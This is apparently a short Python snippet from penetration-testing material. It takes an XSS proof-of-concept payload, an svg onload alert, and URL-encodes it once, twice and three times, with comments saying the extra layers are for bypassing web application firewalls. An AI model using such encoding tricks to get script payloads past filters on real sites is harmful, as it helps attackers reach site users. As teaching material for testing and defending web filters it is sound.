import urllib.parse

# Original payload
payload = '<svg/onload=alert(1)>'

# URL encode
encoded = urllib.parse.quote(payload)
print(f"Encoded: {encoded}")
# Output: %3Csvg%2Fonload%3Dalert%281%29%3E

# URL decode
decoded = urllib.parse.unquote(encoded)
print(f"Decoded: {decoded}")
# Output: <svg/onload=alert(1)>

# Double encode (for WAF bypass)
double_encoded = urllib.parse.quote(encoded)
print(f"Double Encoded: {double_encoded}")
# Output: %253Csvg%252Fonload%253Dalert%25281%2529%253E

# Triple encode (for really strict WAFs)
triple_encoded = urllib.parse.quote(double_encoded)
print(f"Triple Encoded: {triple_encoded}")
# Output: %25253Csvg%25252Fonload%25253Dalert%2525281%252529%25253E
